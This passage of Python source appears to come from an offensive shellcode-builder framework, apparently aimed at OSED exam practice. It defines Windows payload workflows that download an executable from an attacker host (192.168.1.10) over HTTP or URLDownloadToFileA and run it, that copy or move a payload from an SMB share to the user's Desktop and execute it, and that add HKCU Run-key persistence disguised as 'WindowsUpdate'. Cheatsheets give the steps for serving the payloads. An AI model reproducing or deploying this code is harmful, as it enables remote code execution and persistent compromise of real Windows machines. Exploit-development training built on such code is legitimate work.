                AllocateLocal("bytes_total"),

                # InternetOpenA(user_agent, INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0)
                CallAPI(
                    "InternetOpenA",
                    arguments=(
                        AddressOf("user_agent"),
                        Immediate(1),   # INTERNET_OPEN_TYPE_DIRECT
                        Immediate(0),   # lpszProxy = NULL
                        Immediate(0),   # lpszProxyBypass = NULL
                        Immediate(0),   # dwFlags = 0
                    ),
                    result="inet_session",
                ),
                Compare(
                    "inet_session",
                    SuccessPredicate.NONZERO,
                    true_block="open_url",
                    false_block="fail",
                ),
            )),

            Block("open_url", (
                # InternetOpenUrlA(session, url, NULL, 0, 0, 0)
                CallAPI(
                    "InternetOpenUrlA",
                    arguments=(
                        NameRef("inet_session"),
                        AddressOf("url"),
                        Immediate(0),   # lpszHeaders = NULL
                        Immediate(0),   # dwHeadersLength = 0
                        Immediate(0),   # dwFlags = 0
                        Immediate(0),   # dwContext = 0
                    ),
                    result="inet_url",
                ),
                Compare(
                    "inet_url",
                    SuccessPredicate.NONZERO,
                    true_block="alloc_buffer",
                    false_block="fail",
                ),
            )),

            Block("alloc_buffer", (
                # VirtualAlloc(NULL, alloc_size, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)
                CallAPI(
                    "VirtualAlloc",
                    arguments=(
                        Immediate(0),           # lpAddress = NULL
                        Immediate(alloc_size),  # dwSize
                        Immediate(0x3000),      # MEM_COMMIT | MEM_RESERVE
                        Immediate(4),           # PAGE_READWRITE
                    ),
                    result="virt_buf",
                ),
                Compare(
                    "virt_buf",
                    SuccessPredicate.NONZERO,
                    true_block="read_loop",
                    false_block="fail",
                ),
            )),

            Block("read_loop", (
                # Single read of up to alloc_size bytes
                CallAPI(
                    "InternetReadFile",
                    arguments=(
                        NameRef("inet_url"),
                        NameRef("virt_buf"),
                        Immediate(alloc_size),
                        AddressOf("bytes_total"),
                    ),
                    result="read_ret",
                ),
                Compare(
                    "bytes_total",
                    SuccessPredicate.NONZERO,
                    true_block="close_handles",
                    false_block="fail",
                ),
            )),

            Block("close_handles", (
                CallAPI(
                    "InternetCloseHandle",
                    arguments=(NameRef("inet_url"),),
                ),
                CallAPI(
                    "InternetCloseHandle",
                    arguments=(NameRef("inet_session"),),
                ),
                Jump("write_file"),
            )),

            Block("write_file", (
                # CreateFileA(dst_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL)
                CallAPI(
                    "CreateFileA",
                    arguments=(
                        AddressOf("dst_path"),
                        Immediate(0x40000000),  # GENERIC_WRITE
                        Immediate(0),           # dwShareMode = 0
                        Immediate(0),           # lpSecurityAttributes = NULL
                        Immediate(2),           # CREATE_ALWAYS
                        Immediate(0x80),        # FILE_ATTRIBUTE_NORMAL
                        Immediate(0),           # hTemplateFile = NULL
                    ),
                    result="file_handle",
                ),
                Compare(
                    "file_handle",
                    SuccessPredicate.INVALID_HANDLE,
                    true_block="do_write",
                    false_block="fail",
                ),
            )),

            Block("do_write", (
                # WriteFile(file_handle, virt_buf, bytes_total, &bytes_read, NULL)
                CallAPI(
                    "WriteFile",
                    arguments=(
                        NameRef("file_handle"),
                        NameRef("virt_buf"),
                        NameRef("bytes_total"),
                        AddressOf("bytes_read"),
                        Immediate(0),           # lpOverlapped = NULL
                    ),
                ),
                CallAPI(
                    "CloseHandle",
                    arguments=(NameRef("file_handle"),),
                ),
                Jump("exec_payload"),
            )),

            Block("exec_payload", (
                CallAPI(
                    "WinExec",
                    arguments=(AddressOf("dst_path"), Immediate(0)),
                    result="exec_ret",
                ),
                Compare(
                    "exec_ret",
                    SuccessPredicate.NONZERO,
                    true_block="success",
                    false_block="fail",
                ),
            )),

            success,
            fail,
        ),
        entry="entry",
    )


class IRHttpDownloadTemplate(WorkflowTemplate):
    """IR-backed http_download template for CLI integration."""

    def __init__(self) -> None:
        super().__init__(build_http_download_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_http_download_workflow(
            url=config.url or "http://192.168.1.10/payload.exe",
            dst_path=config.dst_path or r"C:\Windows\Temp\payload.exe",
            alloc_size=config.alloc_size or 0x100000,
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        url = config.url or "http://192.168.1.10/payload.exe"
        dst = config.dst_path or r"C:\Windows\Temp\payload.exe"
        return [
            ("Start HTTP server", "python3 -m http.server 80 --directory /path/to/payloads"),
            ("Download URL", url),
            ("Writes to", dst),
            ("Executes after download", dst),
        ]


# ---------------------------------------------------------------------------
# Shared: username + path construction entry blocks
# ---------------------------------------------------------------------------


def _username_path_entry_blocks(
    path_prefix: str,
    path_suffix: str,
) -> tuple[Block, Block]:
    """Build the common entry blocks that resolve the current username and
    construct a destination path at runtime.

    Returns (entry_block, build_path_block).

    After these two blocks, the stack contains:
      - "username_buf" (CHAR_BUFFER_128): filled with the current username
      - "dest_path_buf" (CHAR_BUFFER_260): holds prefix + username + suffix
      - "advapi_dll", "path_prefix", "path_suffix": string slots

    The build_path block jumps to "use_path" on success, "fail" on error.
    """
    return (
        Block("entry", (
            ConstructString("advapi_dll", "advapi32.dll"),
            ConstructString("path_prefix", path_prefix),
            ConstructString("path_suffix", path_suffix),

            AllocateStruct("username_buf", "CHAR_BUFFER_128"),
            AllocateStruct("dest_path_buf", "CHAR_BUFFER_260"),
            AllocateLocal("username_len"),

            CallAPI(
                "LoadLibraryA",
                arguments=(AddressOf("advapi_dll"),),
                result="advapi_base",
            ),

            StoreLocal("username_len", Immediate(128)),

            CallAPI(
                "GetUserNameA",
                arguments=(
                    AddressOf("username_buf"),
                    AddressOf("username_len"),
                ),
                result="getuser_ret",
            ),
            Compare(
                "getuser_ret",
                SuccessPredicate.NONZERO,
                true_block="build_path",
                false_block="fail",
            ),
        )),
        Block("build_path", (
            CallAPI(
                "lstrcpyA",
                arguments=(
                    AddressOf("dest_path_buf"),
                    AddressOf("path_prefix"),
                ),
            ),
            CallAPI(
                "lstrcatA",
                arguments=(
                    AddressOf("dest_path_buf"),
                    AddressOf("username_buf"),
                ),
            ),
            CallAPI(
                "lstrcatA",
                arguments=(
                    AddressOf("dest_path_buf"),
                    AddressOf("path_suffix"),
                ),
            ),
            Jump("use_path"),
        )),
    )


# ---------------------------------------------------------------------------
# Copy to user directory workflow
# ---------------------------------------------------------------------------


def build_copy_to_userdir_workflow(
    src_path: str = r"\\192.168.1.10\share\payload.exe",
    path_prefix: str = r"C:\Users" + "\\",
    path_suffix: str = r"\Desktop\payload.exe",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the copy_to_userdir reference workflow.

    GetUserNameA -> build dest path -> CopyFileA(src, dest) ->
    WinExec(dest) -> exit

    Copies a file to a path constructed from the current username,
    then executes it.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    entry, build_path = _username_path_entry_blocks(path_prefix, path_suffix)
    return Workflow(
        name="ir_copy_to_userdir",
        blocks=(
            entry,
            build_path,
            Block("use_path", (
                ConstructString("src_path", src_path),
                CallAPI(
                    "CopyFileA",
                    arguments=(
                        AddressOf("src_path"),
                        AddressOf("dest_path_buf"),
                        Immediate(0),  # bFailIfExists = FALSE
                    ),
                    result="copy_ret",
                ),
                Compare(
                    "copy_ret",
                    SuccessPredicate.NONZERO,
                    true_block="run_payload",
                    false_block="fail",
                ),
            )),
            Block("run_payload", (
                CallAPI(
                    "WinExec",
                    arguments=(AddressOf("dest_path_buf"), Immediate(0)),
                    result="exec_ret",
                ),
                Compare(
                    "exec_ret",
                    SuccessPredicate.NONZERO,
                    true_block="success",
                    false_block="fail",
                ),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRCopyToUserdirTemplate(WorkflowTemplate):
    """IR-backed copy_to_userdir template for CLI integration."""

    def __init__(self) -> None:
        super().__init__(build_copy_to_userdir_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_copy_to_userdir_workflow(
            src_path=config.src_path or r"\\192.168.1.10\share\payload.exe",
            path_prefix=config.path_prefix or r"C:\Users" + "\\",
            path_suffix=config.path_suffix or r"\Desktop\payload.exe",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        src = config.src_path or r"\\192.168.1.10\share\payload.exe"
        prefix = config.path_prefix or r"C:\Users" + "\\"
        suffix = config.path_suffix or r"\Desktop\payload.exe"
        return [
            ("Source path", src),
            ("Destination pattern", f"{prefix}<username>{suffix}"),
            ("Copies then executes destination", ""),
        ]


# ---------------------------------------------------------------------------
# Copy to user directory workflow (CopyFileExA variant)
# ---------------------------------------------------------------------------


def build_copy_to_userdir_ex_workflow(
    src_path: str = r"\\host\share\payload.exe",
    path_prefix: str = r"C:\Users" + "\\",
    path_suffix: str = r"\Desktop\payload.exe",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the copy_to_userdir_ex reference workflow.

    GetUserNameA -> build dest path -> CopyFileExA(src, dest, NULL, NULL,
    NULL, 0) -> WinExec(dest) -> exit

    Identical to copy_to_userdir but uses CopyFileExA (6 arguments) instead
    of CopyFileA (3 arguments), matching the OSED exam pattern.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    entry, build_path = _username_path_entry_blocks(path_prefix, path_suffix)
    return Workflow(
        name="ir_copy_to_userdir_ex",
        blocks=(
            entry,
            build_path,
            Block("use_path", (
                ConstructString("src_path", src_path),
                CallAPI(
                    "CopyFileExA",
                    arguments=(
                        AddressOf("src_path"),
                        AddressOf("dest_path_buf"),
                        Immediate(0),  # lpProgressRoutine = NULL
                        Immediate(0),  # lpData = NULL
                        Immediate(0),  # pbCancel = NULL
                        Immediate(0),  # dwCopyFlags = 0
                    ),
                    result="copy_ret",
                ),
                Compare(
                    "copy_ret",
                    SuccessPredicate.NONZERO,
                    true_block="run_payload",
                    false_block="fail",
                ),
            )),
            Block("run_payload", (
                CallAPI(
                    "WinExec",
                    arguments=(AddressOf("dest_path_buf"), Immediate(0)),
                    result="exec_ret",
                ),
                Compare(
                    "exec_ret",
                    SuccessPredicate.NONZERO,
                    true_block="success",
                    false_block="fail",
                ),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRCopyToUserdirExTemplate(WorkflowTemplate):
    """IR-backed copy_to_userdir_ex template (CopyFileExA variant)."""

    def __init__(self) -> None:
        super().__init__(build_copy_to_userdir_ex_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_copy_to_userdir_ex_workflow(
            src_path=config.src_path or r"\\host\share\payload.exe",
            path_prefix=config.path_prefix or r"C:\Users" + "\\",
            path_suffix=config.path_suffix or r"\Desktop\payload.exe",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        src = config.src_path or r"\\host\share\payload.exe"
        prefix = config.path_prefix or r"C:\Users" + "\\"
        suffix = config.path_suffix or r"\Desktop\payload.exe"
        return [
            ("Source path", src),
            ("Destination pattern", f"{prefix}<username>{suffix}"),
            ("Uses CopyFileExA (6 args)", ""),
            ("Copies then executes destination", ""),
        ]


# ---------------------------------------------------------------------------
# Move to user directory workflow
# ---------------------------------------------------------------------------


def build_move_to_userdir_workflow(
    src_path: str = r"\\192.168.1.10\share\payload.exe",
    path_prefix: str = r"C:\Users" + "\\",
    path_suffix: str = r"\Desktop\payload.exe",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the move_to_userdir reference workflow.

    GetUserNameA -> build dest path -> MoveFileA(src, dest) ->
    WinExec(dest) -> exit

    Moves a file to a path constructed from the current username,
    then executes it.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    entry, build_path = _username_path_entry_blocks(path_prefix, path_suffix)
    return Workflow(
        name="ir_move_to_userdir",
        blocks=(
            entry,
            build_path,
            Block("use_path", (
                ConstructString("src_path", src_path),
                CallAPI(
                    "MoveFileA",
                    arguments=(
                        AddressOf("src_path"),
                        AddressOf("dest_path_buf"),
                    ),
                    result="move_ret",
                ),
                Compare(
                    "move_ret",
                    SuccessPredicate.NONZERO,
                    true_block="run_payload",
                    false_block="fail",
                ),
            )),
            Block("run_payload", (
                CallAPI(
                    "WinExec",
                    arguments=(AddressOf("dest_path_buf"), Immediate(0)),
                    result="exec_ret",
                ),
                Compare(
                    "exec_ret",
                    SuccessPredicate.NONZERO,
                    true_block="success",
                    false_block="fail",
                ),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRMoveToUserdirTemplate(WorkflowTemplate):
    """IR-backed move_to_userdir template for CLI integration."""

    def __init__(self) -> None:
        super().__init__(build_move_to_userdir_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_move_to_userdir_workflow(
            src_path=config.src_path or r"\\192.168.1.10\share\payload.exe",
            path_prefix=config.path_prefix or r"C:\Users" + "\\",
            path_suffix=config.path_suffix or r"\Desktop\payload.exe",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        src = config.src_path or r"\\192.168.1.10\share\payload.exe"
        prefix = config.path_prefix or r"C:\Users" + "\\"
        suffix = config.path_suffix or r"\Desktop\payload.exe"
        return [
            ("Source path (moved, not copied)", src),
            ("Destination pattern", f"{prefix}<username>{suffix}"),
            ("Moves then executes destination", ""),
        ]


# ---------------------------------------------------------------------------
# HTTP download to user directory workflow
# ---------------------------------------------------------------------------


def build_http_download_to_userdir_workflow(
    url: str = "http://192.168.1.10/payload.exe",
    path_prefix: str = r"C:\Users" + "\\",
    path_suffix: str = r"\Desktop\payload.exe",
    user_agent: str = "Mozilla/5.0",
    alloc_size: int = 0x100000,
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the http_download_to_userdir reference workflow.

    GetUserNameA -> build dest path ->
    InternetOpenA -> InternetOpenUrlA -> VirtualAlloc ->
    InternetReadFile -> InternetCloseHandle x2 ->
    CreateFileA(dest) -> WriteFile -> CloseHandle ->
    WinExec(dest) -> exit

    Downloads a file via HTTP and writes it to a path constructed from
    the current username, then executes it.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    entry, build_path = _username_path_entry_blocks(path_prefix, path_suffix)
    return Workflow(
        name="ir_http_download_to_userdir",
        blocks=(
            entry,
            build_path,

            Block("use_path", (
                ConstructString("user_agent", user_agent),
                ConstructString("url", url),
                AllocateLocal("bytes_read"),
                AllocateLocal("bytes_total"),

                CallAPI(
                    "InternetOpenA",
                    arguments=(
                        AddressOf("user_agent"),
                        Immediate(1),   # INTERNET_OPEN_TYPE_DIRECT
                        Immediate(0),
                        Immediate(0),
                        Immediate(0),
                    ),
                    result="inet_session",
                ),
                Compare(
                    "inet_session",
                    SuccessPredicate.NONZERO,
                    true_block="open_url",
                    false_block="fail",
                ),
            )),

            Block("open_url", (
                CallAPI(
                    "InternetOpenUrlA",
                    arguments=(
                        NameRef("inet_session"),
                        AddressOf("url"),
                        Immediate(0),
                        Immediate(0),
                        Immediate(0),
                        Immediate(0),
                    ),
                    result="inet_url",
                ),
                Compare(
                    "inet_url",
                    SuccessPredicate.NONZERO,
                    true_block="alloc_buffer",
                    false_block="fail",
                ),
            )),

            Block("alloc_buffer", (
                CallAPI(
                    "VirtualAlloc",
                    arguments=(
                        Immediate(0),
                        Immediate(alloc_size),
                        Immediate(0x3000),  # MEM_COMMIT | MEM_RESERVE
                        Immediate(4),       # PAGE_READWRITE
                    ),
                    result="virt_buf",
                ),
                Compare(
                    "virt_buf",
                    SuccessPredicate.NONZERO,
                    true_block="read_loop",
                    false_block="fail",
                ),
            )),

            Block("read_loop", (
                CallAPI(
                    "InternetReadFile",
                    arguments=(
                        NameRef("inet_url"),
                        NameRef("virt_buf"),
                        Immediate(alloc_size),
                        AddressOf("bytes_total"),
                    ),
                    result="read_ret",
                ),
                Compare(
                    "bytes_total",
                    SuccessPredicate.NONZERO,
                    true_block="close_handles",
                    false_block="fail",
                ),
            )),

            Block("close_handles", (
                CallAPI(
                    "InternetCloseHandle",
                    arguments=(NameRef("inet_url"),),
                ),
                CallAPI(
                    "InternetCloseHandle",
                    arguments=(NameRef("inet_session"),),
                ),
                Jump("write_file"),
            )),

            Block("write_file", (
                CallAPI(
                    "CreateFileA",
                    arguments=(
                        AddressOf("dest_path_buf"),
                        Immediate(0x40000000),  # GENERIC_WRITE
                        Immediate(0),
                        Immediate(0),
                        Immediate(2),           # CREATE_ALWAYS
                        Immediate(0x80),        # FILE_ATTRIBUTE_NORMAL
                        Immediate(0),
                    ),
                    result="file_handle",
                ),
                Compare(
                    "file_handle",
                    SuccessPredicate.INVALID_HANDLE,
                    true_block="do_write",
                    false_block="fail",
                ),
            )),

            Block("do_write", (
                CallAPI(
                    "WriteFile",
                    arguments=(
                        NameRef("file_handle"),
                        NameRef("virt_buf"),
                        NameRef("bytes_total"),
                        AddressOf("bytes_read"),
                        Immediate(0),
                    ),
                ),
                CallAPI(
                    "CloseHandle",
                    arguments=(NameRef("file_handle"),),
                ),
                Jump("exec_payload"),
            )),

            Block("exec_payload", (
                CallAPI(
                    "WinExec",
                    arguments=(AddressOf("dest_path_buf"), Immediate(0)),
                    result="exec_ret",
                ),
                Compare(
                    "exec_ret",
                    SuccessPredicate.NONZERO,
                    true_block="success",
                    false_block="fail",
                ),
            )),

            success,
            fail,
        ),
        entry="entry",
    )


class IRHttpDownloadToUserdirTemplate(WorkflowTemplate):
    """IR-backed http_download_to_userdir template for CLI integration."""

    def __init__(self) -> None:
        super().__init__(build_http_download_to_userdir_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_http_download_to_userdir_workflow(
            url=config.url or "http://192.168.1.10/payload.exe",
            path_prefix=config.path_prefix or r"C:\Users" + "\\",
            path_suffix=config.path_suffix or r"\Desktop\payload.exe",
            alloc_size=config.alloc_size or 0x100000,
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        url = config.url or "http://192.168.1.10/payload.exe"
        prefix = config.path_prefix or r"C:\Users" + "\\"
        suffix = config.path_suffix or r"\Desktop\payload.exe"
        return [
            ("Start HTTP server", "python3 -m http.server 80 --directory /path/to/payloads"),
            ("Download URL", url),
            ("Destination pattern", f"{prefix}<username>{suffix}"),
            ("Downloads, writes, then executes", ""),
        ]


# ---------------------------------------------------------------------------
# URL download (single-call via URLDownloadToFileA)
# ---------------------------------------------------------------------------


def build_url_download_workflow(
    url: str = "http://192.168.1.10/payload.exe",
    dst_path: str = r"C:\Users\Public\payload.exe",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the url_download reference workflow.

    LoadLibraryA(urlmon.dll) -> URLDownloadToFileA(NULL, url, dst, 0, NULL)
    -> WinExec(dst) -> exit

    Single API call download, much smaller than the WinInet chain.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    return Workflow(
        name="ir_url_download",
        blocks=(
            Block("entry", (
                ConstructString("urlmon_dll", "urlmon.dll"),
                ConstructString("url", url),
                ConstructString("dst_path", dst_path),
                CallAPI(
                    "LoadLibraryA",
                    arguments=(AddressOf("urlmon_dll"),),
                    result="urlmon_base",
                ),
                CallAPI(
                    "URLDownloadToFileA",
                    arguments=(
                        Immediate(0),          # pCaller = NULL
                        AddressOf("url"),
                        AddressOf("dst_path"),
                        Immediate(0),          # dwReserved
                        Immediate(0),          # lpfnCB = NULL
                    ),
                    result="dl_ret",
                ),
                Compare(
                    "dl_ret",
                    SuccessPredicate.ZERO,      # S_OK == 0
                    true_block="run_payload",
                    false_block="fail",
                ),
            )),
            Block("run_payload", (
                CallAPI(
                    "WinExec",
                    arguments=(AddressOf("dst_path"), Immediate(0)),
                    result="exec_ret",
                ),
                Compare(
                    "exec_ret",
                    SuccessPredicate.NONZERO,
                    true_block="success",
                    false_block="fail",
                ),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRUrlDownloadTemplate(WorkflowTemplate):
    """IR-backed url_download template for CLI integration."""

    def __init__(self) -> None:
        super().__init__(build_url_download_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_url_download_workflow(
            url=config.url or "http://192.168.1.10/payload.exe",
            dst_path=config.dst_path or r"C:\Users\Public\payload.exe",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        url = config.url or "http://192.168.1.10/payload.exe"
        dst = config.dst_path or r"C:\Users\Public\payload.exe"
        return [
            ("Start HTTP server", "python3 -m http.server 80 --directory /path/to/payloads"),
            ("Download URL", url),
            ("Destination path", dst),
            ("Single-call download via URLDownloadToFileA", ""),
        ]


# ---------------------------------------------------------------------------
# URL download to user directory workflow
# ---------------------------------------------------------------------------


def build_url_download_to_userdir_workflow(
    url: str = "http://192.168.1.10/payload.exe",
    path_prefix: str = r"C:\Users" + "\\",
    path_suffix: str = r"\Desktop\payload.exe",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the url_download_to_userdir reference workflow.

    GetUserNameA -> build dest path -> LoadLibraryA(urlmon.dll) ->
    URLDownloadToFileA(NULL, url, dest, 0, NULL) -> WinExec(dest) -> exit

    Single-call download to a runtime-constructed user path.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    entry, build_path = _username_path_entry_blocks(path_prefix, path_suffix)
    return Workflow(
        name="ir_url_download_to_userdir",
        blocks=(
            entry,
            build_path,
            Block("use_path", (
                ConstructString("urlmon_dll", "urlmon.dll"),
                ConstructString("url", url),
                CallAPI(
                    "LoadLibraryA",
                    arguments=(AddressOf("urlmon_dll"),),
                    result="urlmon_base",
                ),
                CallAPI(
                    "URLDownloadToFileA",
                    arguments=(
                        Immediate(0),          # pCaller = NULL
                        AddressOf("url"),
                        AddressOf("dest_path_buf"),
                        Immediate(0),          # dwReserved
                        Immediate(0),          # lpfnCB = NULL
                    ),
                    result="dl_ret",
                ),
                Compare(
                    "dl_ret",
                    SuccessPredicate.ZERO,      # S_OK == 0
                    true_block="run_payload",
                    false_block="fail",
                ),
            )),
            Block("run_payload", (
                CallAPI(
                    "WinExec",
                    arguments=(AddressOf("dest_path_buf"), Immediate(0)),
                    result="exec_ret",
                ),
                Compare(
                    "exec_ret",
                    SuccessPredicate.NONZERO,
                    true_block="success",
                    false_block="fail",
                ),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRUrlDownloadToUserdirTemplate(WorkflowTemplate):
    """IR-backed url_download_to_userdir template for CLI integration."""

    def __init__(self) -> None:
        super().__init__(build_url_download_to_userdir_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_url_download_to_userdir_workflow(
            url=config.url or "http://192.168.1.10/payload.exe",
            path_prefix=config.path_prefix or r"C:\Users" + "\\",
            path_suffix=config.path_suffix or r"\Desktop\payload.exe",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        url = config.url or "http://192.168.1.10/payload.exe"
        prefix = config.path_prefix or r"C:\Users" + "\\"
        suffix = config.path_suffix or r"\Desktop\payload.exe"
        return [
            ("Start HTTP server", "python3 -m http.server 80 --directory /path/to/payloads"),
            ("Download URL", url),
            ("Destination pattern", f"{prefix}<username>{suffix}"),
            ("Single-call download via URLDownloadToFileA", ""),
        ]


# ---------------------------------------------------------------------------
# Registry persistence workflow (HKCU Run key)
# ---------------------------------------------------------------------------


_DEFAULT_REG_KEY = (
    r"Software\Microsoft\Windows\CurrentVersion\Run"
)


def build_registry_persistence_workflow(
    exe_path: str = r"C:\Users\Public\payload.exe",
    reg_key_path: str = _DEFAULT_REG_KEY,
    reg_value_name: str = "WindowsUpdate",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the registry_persistence reference workflow.

    LoadLibraryA(advapi32.dll) ->
    RegOpenKeyExA(HKCU, Run, KEY_SET_VALUE) ->
    lstrlenA(exe_path) -> +1 for null ->
    RegSetValueExA(key, value_name, REG_SZ, exe_path, len) ->
    RegCloseKey -> exit

    Writes exe_path as a REG_SZ value under HKCU\\...\\Run for
    boot persistence.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    return Workflow(
        name="ir_registry_persistence",
        blocks=(
            Block("entry", (
                ConstructString("advapi_dll", "advapi32.dll"),
                ConstructString("reg_key_path", reg_key_path),
                ConstructString("reg_value_name", reg_value_name),
                ConstructString("exe_path", exe_path),
                AllocateLocal("hkey_out"),
                CallAPI(
                    "LoadLibraryA",
                    arguments=(AddressOf("advapi_dll"),),
                    result="advapi_base",
                ),
                CallAPI(
                    "RegOpenKeyExA",
                    arguments=(
                        Immediate(0x80000001),  # HKEY_CURRENT_USER
                        AddressOf("reg_key_path"),
                        Immediate(0),           # ulOptions
                        Immediate(0x0002),      # KEY_SET_VALUE
                        AddressOf("hkey_out"),
                    ),
                    result="reg_open_ret",
                ),
                Compare(
                    "reg_open_ret",
                    SuccessPredicate.ZERO,       # ERROR_SUCCESS == 0
                    true_block="set_value",
                    false_block="fail",
                ),
            )),
            Block("set_value", (
                CallAPI(
                    "lstrlenA",
                    arguments=(AddressOf("exe_path"),),
                    result="path_len",
                ),
                CallAPI(
                    "RegSetValueExA",
                    arguments=(
                        NameRef("hkey_out"),
                        AddressOf("reg_value_name"),
                        Immediate(0),           # Reserved
                        Immediate(1),           # REG_SZ
                        AddressOf("exe_path"),
                        NameRef("path_len"),    # cbData (lstrlenA excludes null, but REG_SZ size includes it; +1 handled by push-string null terminator already on stack)
                    ),
                    result="reg_set_ret",
                ),
                CallAPI(
                    "RegCloseKey",
                    arguments=(NameRef("hkey_out"),),
                ),
                Compare(
                    "reg_set_ret",
                    SuccessPredicate.ZERO,       # ERROR_SUCCESS == 0
                    true_block="success",
                    false_block="fail",
                ),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRRegistryPersistenceTemplate(WorkflowTemplate):
    """IR-backed registry_persistence template for CLI integration."""

    def __init__(self) -> None:
        super().__init__(build_registry_persistence_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_registry_persistence_workflow(
            exe_path=config.exe_path or r"C:\Users\Public\payload.exe",
            reg_key_path=config.reg_key_path or _DEFAULT_REG_KEY,
            reg_value_name=config.reg_value_name or "WindowsUpdate",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        exe = config.exe_path or r"C:\Users\Public\payload.exe"
        key = config.reg_key_path or _DEFAULT_REG_KEY
        val = config.reg_value_name or "WindowsUpdate"
        return [
            ("Registry hive", "HKEY_CURRENT_USER"),
            ("Key path", key),
            ("Value name", val),
            ("Value data (REG_SZ)", exe),
            ("Persistence: runs on user login", ""),
        ]


# ---------------------------------------------------------------------------
# CreateProcessA workflow (10-arg call with structs)
# ---------------------------------------------------------------------------

_STARTF_USESTDHANDLES = 0x00000100


def build_create_process_workflow(
    command: str = "cmd.exe",
    exit_strategy: ExitStrategy = ExitStrategy.EXIT_PROCESS,
) -> Workflow:
    """Build the create_process reference workflow.

    ZeroStruct(STARTUPINFOA) -> set cb -> ZeroStruct(PROCESS_INFORMATION) ->
    CreateProcessA(NULL, cmd, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi) ->
    exit

    Demonstrates the full 10-argument CreateProcessA call with struct
    initialization, as required by the OSED exam pattern.
    """
    success, fail = _make_exit_blocks(exit_strategy)
    return Workflow(
        name="ir_create_process",
        blocks=(
            Block("entry", (
                ConstructString("cmd", command),
                AllocateStruct("si", "STARTUPINFOA"),
                AllocateStruct("pi", "PROCESS_INFORMATION"),
                ZeroStruct("si"),
                WriteStructField("si", "cb", Immediate(0x44)),
                ZeroStruct("pi"),
                CallAPI(
                    "CreateProcessA",
                    arguments=(
                        Immediate(0),       # lpApplicationName = NULL
                        AddressOf("cmd"),   # lpCommandLine
                        Immediate(0),       # lpProcessAttributes = NULL
                        Immediate(0),       # lpThreadAttributes = NULL
                        Immediate(0),       # bInheritHandles = FALSE
                        Immediate(0),       # dwCreationFlags = 0
                        Immediate(0),       # lpEnvironment = NULL
                        Immediate(0),       # lpCurrentDirectory = NULL
                        AddressOf("si"),    # lpStartupInfo
                        AddressOf("pi"),    # lpProcessInformation
                    ),
                    result="cpa_ret",
                ),
                Compare("cpa_ret", SuccessPredicate.NONZERO,
                        true_block="success", false_block="fail"),
            )),
            success,
            fail,
        ),
        entry="entry",
    )


class IRCreateProcessTemplate(WorkflowTemplate):
    """IR-backed create_process template (full 10-arg CreateProcessA)."""

    def __init__(self) -> None:
        super().__init__(build_create_process_workflow())

    def _resolve_workflow(self, config: TemplateConfig) -> Workflow:
        strategy = _parse_exit_strategy(config.exit_strategy)
        return build_create_process_workflow(
            command=config.command or "cmd.exe",
            exit_strategy=strategy,
        )

    def cheatsheet(self, config: TemplateConfig) -> list[tuple[str, str]]:
        return [
            ("Command", config.command or "cmd.exe"),
            ("Uses CreateProcessA (10 args)", ""),
            ("STARTUPINFOA.cb = 0x44", ""),
            ("PROCESS_INFORMATION zeroed before call", ""),
        ]


# ---------------------------------------------------------------------------
# Service persistence workflow (SCM)
# ---------------------------------------------------------------------------


def build_service_persist_workflow(
    exe_path: str = r"C:\Users\Public\payload.exe",
